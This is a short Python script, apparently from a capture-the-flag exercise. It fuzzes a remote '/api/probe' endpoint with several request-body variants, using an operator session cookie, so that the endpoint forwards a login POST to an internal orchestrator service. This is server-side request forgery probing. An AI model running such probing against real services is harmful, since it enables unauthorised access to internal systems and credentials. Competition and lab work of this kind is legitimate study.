import sys,time,json
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
OP=token("operator")
EMAIL=open('/home/thinh/ctf/bypassctf/scratch/72/user.txt').read().strip()
PW="Passw0rd!x"
url="http://orchestrator:3000/api/login"
tests=[
 ("baseline no method", {"url":url}),
 ("method+body", {"url":url,"method":"POST","body":json.dumps({"email":EMAIL,"password":PW}),"headers":{"Content-Type":"application/json"}}),
 ("method+json", {"url":url,"method":"POST","json":{"email":EMAIL,"password":PW}}),
 ("method+data", {"url":url,"method":"POST","data":{"email":EMAIL,"password":PW}}),
 ("method lower", {"url":url,"method":"post","data":json.dumps({"email":EMAIL,"password":PW})}),
 ("method+form", {"url":url,"method":"POST","form":{"email":EMAIL,"password":PW}}),
 ("request_method", {"url":url,"request_method":"POST","data":json.dumps({"email":EMAIL,"password":PW})}),
 ("http_method", {"url":url,"http_method":"POST","data":json.dumps({"email":EMAIL,"password":PW})}),
]
for name,body in tests:
    st,b=probe("http://orchestrator:9000/health", OP) if False else (None,None)
    import urllib.request, urllib.error
    req=urllib.request.Request("http://20.207.193.56:8796/api/probe", data=json.dumps(body).encode(),
        headers={"Content-Type":"application/json","Cookie":"ct_session="+OP})
    try:
        with urllib.request.urlopen(req, timeout=15) as r: st=r.status; rb=r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: st=e.code; rb=e.read().decode(errors="replace")
    except Exception as e: st=-1; rb=str(e)
    print(f"{name:22} -> outer={st} {rb[:260]!r}", flush=True)
    time.sleep(0.8)
